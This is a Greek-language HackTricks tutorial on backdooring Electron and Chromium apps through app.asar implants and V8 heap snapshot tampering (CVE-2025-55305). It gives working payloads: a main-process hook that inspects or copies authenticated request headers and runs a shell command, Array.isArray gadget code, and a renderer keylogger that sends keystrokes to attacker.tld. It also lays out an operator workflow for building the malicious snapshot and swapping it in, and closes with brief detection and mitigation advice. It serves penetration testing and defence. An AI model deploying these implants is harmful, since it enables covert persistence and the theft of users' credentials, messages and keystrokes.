# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Τοπική εισαγωγή κώδικα και παραποίηση στιγμιότυπου στο Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Τοπική εισαγωγή κώδικα στο Electron

Αν μπορείτε να τροποποιήσετε ή να οργανοποιήσετε μια τοπικά εγκατεστημένη εφαρμογή Electron, ίσως μπορέσετε να την κάνετε να εκτελέσει αυθαίρετη JavaScript. Δείτε:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Για μια τοπική επιφάνεια εντοπισμού σφαλμάτων Node inspector ή Chromium DevTools, δείτε την ενότητα [Κατάχρηση εντοπισμού σφαλμάτων Node inspector/CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Εκμετάλλευση μετά την παραβίαση: εμφυτεύματα ASAR/κύριας διεργασίας

Αν αποκτήσετε **πρόσβαση εγγραφής** στον κατάλογο πόρων μιας εφαρμογής Electron, μια πολύ πρακτική δυνατότητα μετά την παραβίαση είναι να **τροποποιήσετε το `app.asar`** (ή το αρχείο εισόδου JavaScript που φορτώνει) και να περιμένετε να επανεκκινήσει ο χρήστης την εφαρμογή. Σε αντίθεση με ένα XSS μόνο στη διεργασία απόδοσης, ο κώδικας που φορτώνεται από την **κύρια διεργασία** εκτελείται στο **περιβάλλον εκτέλεσης Node.js** της εφαρμογής, οπότε συνήθως μπορεί να έχει πρόσβαση στο **σύστημα αρχείων**, να εκκινεί εντολές και να παρεμβάλλεται στα API του Electron, καθώς και να επιθεωρεί την κατάσταση της εφαρμογής μετά τον έλεγχο ταυτότητας.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Τυπική ροή εργασίας:

1. Εξαγάγετε το `app.asar` και εντοπίστε το πραγματικό αρχείο εκκίνησης από το `package.json` (`main`) ή την υπάρχουσα λογική εκκίνησης.
2. Προσθέστε έναν μικρό φορτωτή στην **κύρια διεργασία** (ή ένα άγκιστρο preload/κύριας διεργασίας) και επανασυσκευάστε το αρχείο.
3. Περιμένετε να ξεκινήσει ξανά η εφαρμογή και χρησιμοποιήστε το εμφύτευμα για να καταγράψετε δεδομένα κατά την εκτέλεση, αφού ο χρήστης ξεκλειδώσει ή συνδεθεί στην εφαρμογή επιφάνειας εργασίας.

Παράδειγμα ελάχιστης τροποποίησης εκκίνησης:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Πρακτικές επιπτώσεις:

- **Κλοπή δεδομένων από έμπιστες εφαρμογές-πελάτες**: μόλις η εφαρμογή επιφάνειας εργασίας αποκρυπτογραφήσει ή φορτώσει δεδομένα για τον χρήστη, το εμφύτευμα μπορεί να τα διαβάσει από το περιβάλλον εκτέλεσης. Γι’ αυτό οι **πελάτες ανταλλαγής μηνυμάτων με κρυπτογράφηση από άκρο σε άκρο (E2EE)** (Signal/Slack/Mattermost) και οι **διαχειριστές θησαυροφυλακίων/μυστικών** εξακολουθούν να αποτελούν ενδιαφέροντες στόχους στο επίπεδο του τελικού σημείου.
- **Κατάχρηση συνεδριών/διακριτικών**: τα εμφυτεύματα Electron μπορούν να κλέψουν cookie εφαρμογών, διακριτικά bearer, κεφαλίδες αιτημάτων, αρχεία χώρων εργασίας ή διαπιστευτήρια αποθετηρίων στα οποία έχει πρόσβαση η εκτελούμενη εφαρμογή-πελάτης (για παράδειγμα, μέσω επεκτάσεων VS Code με έλεγχο ταυτότητας ή ενσωματώσεων Git).
- **Μεταπήδηση μέσω του περιβάλλοντος του θύματος**: μια τροποποιημένη εφαρμογή μπορεί να λειτουργήσει ως διακομιστής μεσολάβησης για αιτήματα μέσω του σταθμού εργασίας του θύματος, επαναχρησιμοποιώντας τη διεύθυνση IP, το αποτύπωμα TLS και τη συνεδρία εφαρμογής του θύματος, αντί να εξάγει μόνο ακατέργαστα διακριτικά.

> [!NOTE]
> Αν ο στόχος έχει ενεργοποιήσει την **ακεραιότητα ASAR** / **OnlyLoadAppFromAsar** ή τις ενισχυμένες **ασφάλειες (fuses)** του Electron, ίσως χρειαστείτε διαφορετικό μηχανισμό τοπικής φόρτωσης κώδικα (για παράδειγμα, κατάχρηση fuse ή παραποίηση στιγμιότυπου). Δείτε τη σελίδα έγχυσης ειδικά για macOS για περισσότερες επιλογές τοπικών εμφυτευμάτων και λεπτομέρειες σχετικά με τα fuse.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Τοπική δημιουργία κερκόπορτας μέσω παραποίησης στιγμιότυπου σωρού V8 (Electron/Chromium) – CVE-2025-55305

Οι εφαρμογές που βασίζονται σε Electron και Chromium αποσειριοποιούν κατά την εκκίνηση ένα προκατασκευασμένο στιγμιότυπο σωρού V8 (`v8_context_snapshot.bin` και, προαιρετικά, `browser_v8_context_snapshot.bin`) για την αρχικοποίηση κάθε απομονωμένης παρουσίας V8 (κύριας διεργασίας, preload, διεργασίας απόδοσης). Ιστορικά, οι ασφάλειες ακεραιότητας του Electron δεν αντιμετώπιζαν αυτά τα στιγμιότυπα ως εκτελέσιμο περιεχόμενο, οπότε δεν καλύπτονταν ούτε από την επιβολή ακεραιότητας μέσω fuse ούτε από τους ελέγχους υπογραφής κώδικα του λειτουργικού συστήματος. Ως αποτέλεσμα, η αντικατάσταση του στιγμιότυπου σε μια εγκατάσταση εγγράψιμη από τον χρήστη παρείχε κρυφή, επίμονη εκτέλεση κώδικα μέσα στην εφαρμογή, χωρίς τροποποίηση των υπογεγραμμένων δυαδικών αρχείων ή του ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Βασικά σημεία

- Κενό ακεραιότητας: τα `EnableEmbeddedAsarIntegrityValidation` και `OnlyLoadAppFromAsar` επικυρώνουν τη JavaScript της εφαρμογής μέσα στο ASAR, αλλά δεν κάλυπταν τα στιγμιότυπα σωρού V8 (CVE-2025-55305). Αντίστοιχα, το Chromium δεν ελέγχει την ακεραιότητα των στιγμιότυπων.<sup>[[3]](#references)[[4]](#references)</sup>
- Προϋποθέσεις επίθεσης: Εγγραφή τοπικού αρχείου στον κατάλογο εγκατάστασης της εφαρμογής. Αυτό είναι συνηθισμένο σε συστήματα όπου οι εφαρμογές Electron ή τα προγράμματα περιήγησης Chromium είναι εγκατεστημένα σε διαδρομές στις οποίες μπορεί να γράψει ο χρήστης (π.χ., %AppData%\Local στα Windows· /Applications, με επιφυλάξεις, στο macOS).
- Αποτέλεσμα: Αξιόπιστη εκτέλεση JavaScript του εισβολέα σε οποιοδήποτε isolate μέσω αλλοίωσης ενός συχνά χρησιμοποιούμενου ενσωματωμένου στοιχείου («gadget»), με δυνατότητα διατήρησης της πρόσβασης και παράκαμψης της επαλήθευσης υπογραφής κώδικα.
- Επιφάνεια που επηρεάζεται: Εφαρμογές Electron (ακόμη και με ενεργοποιημένα τα fuses) και προγράμματα περιήγησης βασισμένα στο Chromium που φορτώνουν στιγμιότυπα από τοποθεσίες στις οποίες μπορεί να γράψει ο χρήστης.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Δημιουργία κακόβουλου στιγμιότυπου χωρίς μεταγλώττιση του Chromium

- Χρησιμοποιήστε το προμεταγλωττισμένο πακέτο `electron-mksnapshot` για να μεταγλωττίσετε ένα ωφέλιμο φορτίο JS σε στιγμιότυπο και να αντικαταστήσετε το `v8_context_snapshot.bin` της εφαρμογής.<sup>[[5]](#references)[[6]](#references)</sup>

Ελάχιστο ωφέλιμο φορτίο που προκαλεί σφάλμα όταν καλείται το `Array.isArray`:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Δρομολόγηση ωφέλιμου φορτίου με επίγνωση των isolate (εκτέλεση διαφορετικού κώδικα στο main και στο renderer)

- Εντοπισμός διεργασίας main: Καθολικά στοιχεία διαθέσιμα μόνο στο Node.js, όπως τα `process.pid`, `process.binding()` ή `process.dlopen`, είναι παρόντα στο isolate της διεργασίας main.
- Εντοπισμός browser/renderer: Καθολικά στοιχεία διαθέσιμα μόνο στο πρόγραμμα περιήγησης, όπως το `alert`, είναι διαθέσιμα κατά την εκτέλεση σε περιβάλλον εγγράφου.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Παράδειγμα gadget που διερευνά μία φορά τις δυνατότητες του Node.js στη διεργασία main

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC κλοπής δεδομένων από το περιβάλλον renderer/browser (π.χ., Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Ροή εργασίας χειριστή

1) Γράψτε το `payload.js` ώστε να αλλοιώνει ένα συνηθισμένο ενσωματωμένο στοιχείο (π.χ. το `Array.isArray`) και, προαιρετικά, να εκτελεί διαφορετικό κώδικα ανάλογα με το isolate.
2) Δημιουργήστε το στιγμιότυπο χωρίς τον πηγαίο κώδικα του Chromium, χρησιμοποιώντας κύρια έκδοση του `electron-mksnapshot` που αντιστοιχεί στην κύρια έκδοση του Electron-στόχου:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Αντικαταστήστε τα αρχεία στιγμιότυπου της εφαρμογής-στόχου σύμφωνα με τη ρύθμιση των fuse:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (χρησιμοποιείται από τις μη-main διεργασίες και από τη διεργασία main, εκτός αν είναι ενεργοποιημένο το fuse separate-browser-snapshot)
   - `browser_v8_context_snapshot.bin` (χρησιμοποιείται από τη διεργασία main όταν είναι ενεργοποιημένο το `LoadBrowserProcessSpecificV8Snapshot`)
4) Εκκινήστε την εφαρμογή· το gadget εκτελείται κάθε φορά που χρησιμοποιείται το επιλεγμένο ενσωματωμένο στοιχείο.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Σημειώσεις και παράγοντες που πρέπει να ληφθούν υπόψη

- Παράκαμψη ακεραιότητας/υπογραφής: Τα αρχεία στιγμιότυπου δεν αντιμετωπίζονται ως εγγενή εκτελέσιμα αρχεία από τους ελέγχους υπογραφής κώδικα και (ιστορικά) δεν καλύπτονταν από τα fuse του Electron ή τους ελέγχους ακεραιότητας του Chromium.
- Μόνιμη πρόσβαση: Η αντικατάσταση του στιγμιότυπου σε εγκατάσταση στην οποία μπορεί να γράψει ο χρήστης συνήθως διατηρείται μετά την επανεκκίνηση της εφαρμογής και φαίνεται σαν να ανήκει σε υπογεγραμμένη, νόμιμη εφαρμογή.
- Προγράμματα περιήγησης Chromium: Η ίδια μέθοδος παραποίησης εφαρμόζεται στο Chrome και στα παράγωγά του που είναι εγκατεστημένα σε τοποθεσίες στις οποίες μπορεί να γράψει ο χρήστης. Το Chrome διαθέτει άλλα μέτρα προστασίας ακεραιότητας, αλλά εξαιρεί ρητά τις επιθέσεις με φυσική τοπική πρόσβαση από το μοντέλο απειλών του.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Εντοπισμός και μέτρα μετριασμού

- Αντιμετωπίστε τα στιγμιότυπα ως εκτελέσιμο περιεχόμενο και συμπεριλάβετέ τα στους ελέγχους ακεραιότητας (διόρθωση CVE-2025-55305).
- Προτιμήστε θέσεις εγκατάστασης στις οποίες έχει δικαίωμα εγγραφής μόνο ο διαχειριστής· ορίστε ως βάση και παρακολουθείτε τα αποτυπώματα κατακερματισμού των `v8_context_snapshot.bin` και `browser_v8_context_snapshot.bin`.
- Εντοπίζετε την αλλοίωση ενσωματωμένων λειτουργιών κατά την αρχική εκτέλεση και μη αναμενόμενες αλλαγές στα στιγμιότυπα· ειδοποιείτε όταν τα στιγμιότυπα που αποσειριοποιήθηκαν δεν συμφωνούν με τις αναμενόμενες τιμές.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [JS-Tap v3: Μεταγενέστερη εκμετάλλευση τελικού σημείου με εμφυτεύματα JavaScript](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Παράκαμψη των ελέγχων ακεραιότητας κώδικα για τοπική εγκατάσταση κερκόπορτας στα Signal, 1Password, Slack και άλλα](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Ασφάλειες Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Ακεραιότητα ASAR του Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Προσαρμοσμένα στιγμιότυπα εκκίνησης V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: Απενεργοποίηση φόρτωσης μη υπογεγραμμένου κώδικα (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Συχνές ερωτήσεις ασφαλείας του Chrome: οι επιθέσεις με φυσική πρόσβαση στη συσκευή δεν εμπίπτουν στο πεδίο εφαρμογής](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
